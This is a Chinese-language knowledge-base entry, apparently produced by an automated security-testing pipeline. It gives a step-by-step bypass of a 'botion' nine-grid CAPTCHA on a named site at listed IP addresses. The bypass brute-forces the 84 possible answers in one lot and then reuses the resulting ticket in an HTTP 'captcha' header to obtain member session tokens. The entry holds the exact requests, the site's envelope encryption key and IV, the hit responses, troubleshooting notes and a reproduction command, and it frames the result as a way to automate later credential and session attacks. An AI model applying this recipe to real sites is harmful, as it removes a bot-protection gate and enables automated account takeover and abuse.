# 结论

botion 的**九宫格点选**型验证码（`select`，与同族常见 `slide` 滑块不是一套）在两道关卡上同时失效：

1. **答案空间可枚举**：`POST /botion/api/verify` 只校验 3 个格子的坐标，答案空间 `C(9,3)=84`；同一 `lot_number` 内失败不轮换挑战、不返回 429、不锁定账号，`fail_count` 只累加不封顶。脚本第 6 发即命中，服务端回吐**真实** `seccode`（`pass_token` / `gen_time` / `captcha_output`）。
2. **票据载体可被纯 HTTP 复用**：同族 `/hall/api` 站群的会员登录**不从 body 读验证码**，而是要求把四元组 JSON 串放进 **HTTP 头 `captcha`**（且必须包含 `captcha_output`）。带上它后 `/hall/api/member/login` 由 94B / `41001126` 直接翻为 200 / `code:1`，回吐 `session_key` / `jwt_token` / `userkey`。

因此这条链**不需要浏览器、不需要 CDP、不需要真实拖拽**：一个已知口令的自有账号 + 纯 curl/python 即可把「验证码门」从登录链路上摘掉。

> **与既有 botion 条目的关系（重要，别混）**
> - kb#771：botion **滑块** `1124 → /load` 素材匿名获取面，明确**未过校验、无会话**。
> - kb#1260 / kb#1263：botion **滑块** 用「headless Chromium + CDP 真实拖拽」一次穿过 `/verify`。
> - **本条**：botion **九宫格点选**，用「纯 HTTP 枚举答案空间 + HTTP 头 captcha 四元组」穿过。组件形态、载荷（`userresponse` vs `w=6` 轨迹）、票据载体（HTTP 头 vs body/浏览器）、判据全部不同，不重叠。

# 适用面

任何使用 botion 验证码做登录/注册/提现前置门，且满足以下两点的站点：

- `/botion/api/load` 的 `captcha_type/risk_type` 为**点选（select / 九宫格）**而不是 slide；
- 会员登录侧把验证码票据放在 **HTTP 头 `captcha`**（可用负向对照一发确认，见 Step 4）。

判据强度只看两件事：`/botion/api/verify` 是否回 `result:"success"` 且给 `seccode`；`/hall/api/member/login` 是否由 94B/`41001126` 翻为 `code:1` 且 `account_type≠1`。

# 前置条件

1. `siteCode:1382` 的同后端网关可达（本条为 `140.150.9.179`，主站 `153.43.181.9:5001`）。
2. **完整设备头族**：`siteCode` / `domain` / `platformType:5` / `x-object-id` / `x-device` / `browserfingerid` / `x-version:v7.6.7` / `timestamp` / `x-data-mode: json_cipher`。缺头会落到 2006「参数异常」或 410099 设备档，看上去像"验证码不成立"，实为假阴性。
3. `/hall/api` 信封密钥：`k1=46233ef7d5e864a0`（= `md5(staticToken+md5(staticToken))[2:18]`，由站点**公开**静态游客 token 派生；该 token 从 `GET /hall/api/gohal/getSysInfo?siteCode=1382&os_type=1` → `data.token` 取，非会话凭据）、`IV="5421698523412578"`、`AES-128-CBC` + `ZeroPadding`、输出裸 base64。
4. 一个**自有**测试账号（本条为站点已有的自有账号 `<TEST_USER>` / `<REDACTED>`）。
5. 出站直连：`curl -sk --noproxy '*' --http2`，单发间隔 ≥1.2s。

# Step 0 —— 取当轮挑战（fresh lot，取到后不要 reload）

```http
GET /botion/api/load?captcha_id=<CAPTCHA_ID>&challenge=<uuid4>&client_type=web&lang=zho&callback=botion_<13位ms> HTTP/1.1
Host: <同后端网关>
siteCode: 1382
domain: 153.43.181.9:5001
platformType: 5
x-data-mode: json_cipher
x-object-id: {...}
x-version: v7.6.7
timestamp: <ms>
```

```json
200 JSONP: botion_<ms>({"status":"success","data":{
  "lot_number":"1813b08541384821...",
  "payload":"...",
  "process_token":"...",
  "payload_protocol":1,
  "pt":"1"
}})
```

**注意**：`/load` 会换 `lot_number`。枚举过程中**不要重新 load**，否则前面所有 `fail_count` 与 `lot` 绑定全部作废。

# Step 1 —— 同 lot 内枚举答案（C(9,3)=84）

```http
POST /botion/api/verify
body = {
  "callback":"botion_<ms>",
  "captcha_id":"<CAPTCHA_ID>",
  "challenge":"<uuid4>",
  "client_type":"web",
  "lot_number":"<上一步>",
  "risk_type":"slide",
  "payload":"<上一步>",
  "process_token":"<上一步>",
  "payload_protocol":1,
  "pt":"1",
  "w":"<hex(AES-128-CBC(明文, key=16字符guid, IV='0'*16)) + hex(RSA1024(guid))>",
  "…其余 13 键逐字固定…",
  "userresponse":[[row+1,col+1], …]
}
```

要点：

- **答案载体只有 `userresponse`**，格式为 `[[row+1, col+1], …]`，**1 基坐标**；其余 13 键逐字沿用上一轮实测明文不变。
- 每发都必须**重算 `w`**：`w = hex(AES-128-CBC(明文, key=16 字符 guid, IV='0'*16)) + hex(RSA1024(guid))`。`guid` 为客户端 16 字符值，`RSA1024` 公钥两者均取自站点加载的 botion SDK（`botion.js`），复刻实现见执行机 `chainD.py`。
- 枚举顺序按字典序即可：`[0,1,2] → [0,1,3] → [0,1,4] → [0,1,5] → [0,1,6] → [0,1,7] …`

实测回显（本条）：

```
E000 [0,1,2] → result:fail  fail_count:1  len=1316
E001 [0,1,3] → result:fail  fail_count:2  len=1316
E002 [0,1,4] → result:fail  fail_count:3  len=1316
E003 [0,1,5] → result:fail  fail_count:4  len=1316
E004 [0,1,6] → result:fail  fail_count:5  len=1316
E005 [0,1,7] → result:"success" fail_count:5 len=1927   ← 命中
```

命中响应：

```json
{"status":"success","data":{
  "result":"success","fail_count":5,
  "seccode":{
    "captcha_id":"fb563cdbdef8b3ab730527afa51db3d8",
    "lot_number":"1813b085...",
    "pass_token":"99641572f203415d9935...",
    "gen_time":"1794320441",
    "captcha_output":"PLWuBrGd..."
  }}}
```

**判据**：`status=success` + `result=success` + `seccode` 五字段齐全。全程无 429、无账号锁定、`lot` 不轮换 ⇒ 答案空间可枚举、无尝试上限。

# Step 2 —— 先做「票据真实性」自证（省登录包）

这一步非常划算：它把「票据是不是真的」与「登录侧收不收」解耦。

```http
POST /hall/api/member/geetest/validate/v4
body = {"encryptString":"<enc({account, referer, captcha_id, lot_number, captcha_output, pass_token, gen_time, mode:1})>"}
```

```json
200 / 109B {"code":1,"msg":"返回成功","data":""}     ← mode:1
200 / 109B 同档                                      ← mode:0
```

对照：**伪值**恒 `4100405`「二次验证失败」。离开 4100405 就说明这枚 `seccode` 是服务端认可的真票。

# Step 3 —— 主判据：只动 HTTP 头 captcha 换会话

```http
POST /hall/api/member/login
host: <同后端网关>
siteCode: 1382
domain: 153.43.181.9:5001
platformType: 5
x-data-mode: json_cipher
x-version: v7.6.7
x-object-id: {...}
x-device: {...}
browserfingerid: {...}
token: <站点静态游客 token，如 b2e3d672-9d88-47a7-81b4-9d7ffc62054f>
captcha: {"captcha_id":"…","lot_number":"…","pass_token":"…","gen_time":"…","captcha_output":"…"}   ← 整串 JSON 字符串

{"encryptString":"<enc({\"os_type\":1,\"loginId\":\"<uuid4>\",\"pkgId\":1,\"clientType\":5,\"username\":\"<TEST_USER>\",\"userpass\":\"<REDACTED>\",\"loginType\":1,\"networkType\":\"WIFI\",\"version\":9,\"domain\":\"153.43.181.9:5001\"})>"}
```

回显（本条）：

```
HTTP/2 200 / 3541B
x-env-go-biz-member-center-v2: 0
x-env-go-biz-risk-server: 0
access-control-expose-headers: X-Trace-ID, newjwt, token
```

解密后：

```json
{"code":1,"msg":"返回成功","time":1794320442,"data":{
  "session_key":"<REDACTED>","jwt_token":"<REDACTED>","userkey":"<REDACTED>",
  "username":192718406,"account_type":2,
  "platfromid":"<TEST_USER>","currency":"CNY","withdrawCount":0,
  "permissionOpt":{"hasWithdrawAccount":false,"hasPassword":true}}}
```

**判据**：

- `code:1` 且 `data.session_key` / `jwt_token` / `userkey` 三件全非空；
- `account_type ≠ 1`（1 = 游客档），`username` 为会员**数值** ID；
- 与站点**静态游客 token**（如 `b2e3d672-…`）完全不同 ⇒ 会话是新签发的，不是静态值。

# Step 4 —— 严格单变量对照（证明载体与字段集唯一）

body 逐字不变，只改头 `captcha`：

| 变体 | 头 captcha 形态 | 回显 |
|---|---|---|
| L1 | 完整四元组（含 `captcha_output`） | **200 / 3541B / code:1** |
| L2 | 四元组去掉 `captcha_output` | 200 / 94B `{"errorCode":41001126,"code":1126,"msg":"fb563cdb…"}` |
| L3 | 直接放 `pass_token` 原串 | 200 / 94B 同上 |
| L4 | 完整四元组 + body 里追加 `geeToken` | 200 / 94B 同上 |

⇒ 唯一有效形态是「**HTTP 头 `captcha` 携带含 `captcha_output` 的完整四元组**」。3 发同档 + 1 发翻档，排除统一拦截层伪造与"宿主猜错"的可能。

# 失败排查

| 现象 | 真实原因 |
|---|---|
| 200 / 94B / `41001126`，`msg` 就是 `captcha_id` | 头 `captcha` 缺 `captcha_output`（最常见）／传成 `pass_token` 原串／放错载体 |
| body 加 `geeToken` 无效 | 该站登录侧根本不读 body 的验证码键，只读 HTTP 头 `captcha` |
| `4100405`「二次验证失败」 | 票据被二验端点判伪：多半复用了旧 `lot`，或枚举成功后二次 `/load` 覆盖了 lot |
| `verify` 恒 `result:fail`，`fail_count` 一直涨 | `userresponse` 用了 0 基坐标；或已换 lot 但仍用旧 `payload`/`process_token` |
| 2006「参数异常」/ 410099 | 设备头族不全（缺 `siteCode`/`domain`/`platformType`/`x-object-id`/`x-device`/`browserfingerid`/`x-version`/`timestamp`） |
| `verify` 回 success 但 login 不翻档 | 口令错 / 账号被风控 / 该站登录侧字段契约不同（先跑 Step 4 的三发对照定位载体） |
| 429 或账号锁定 | 说明该站已加尝试上限，本条结论不适用（此时退回浏览器路线，见 kb#1260） |

# 影响与边界

- **成立**：点选验证码答案空间仅 84 组且无尝试上限，可脚本枚举；真实票据可换取有效会员会话（本次为站点自有测试账号）。
- **未做（别夸大）**：未对他人账号做口令凭据强度验证（不越过授权范围）；未取得任何资金面档位翻越证据；未做任何写操作。
- 价值定位：把「验证码门」从登录链路上**零成本、零浏览器**地摘除，使后续凭据审计 / 会话取得 / 资金链验证可全自动跑；单靠本条不构成登录绕过（仍需要一个已知口令的账号）。

# 复现命令（原环境）

```bash
cd /root/artex/data/tasks/151/i62027 && python3 chainD.py
```

产物：`D0_load` / `E000–E005` / `S1_v4_mode1` / `S2_v4_mode0` / `L1_cap_quad_full` / `L2` / `L3` / `L4` 的 `.req/.reqbody.json/.plain.json/.hdr/.body` 成对文件 + `HIT_D.json` + `enum_log_D.json` + `counter.json`。

# 与既有条目的差异

| 条目 | 组件形态 | 打穿方式 | 与本条关系 |
|---|---|---|---|
| kb#771 | botion **滑块** | 仅素材匿名获取，**未过校验/无会话** | 不同形态 |
| kb#1260 / kb#1263 | botion **滑块** | headless Chromium + CDP 真实拖拽 | 不同形态、不同载荷（轨迹 `w=6` vs 坐标 `userresponse`） |
| **本条** | botion **九宫格点选** | 纯 HTTP 枚举 84 组 + HTTP 头 captcha 四元组 | — |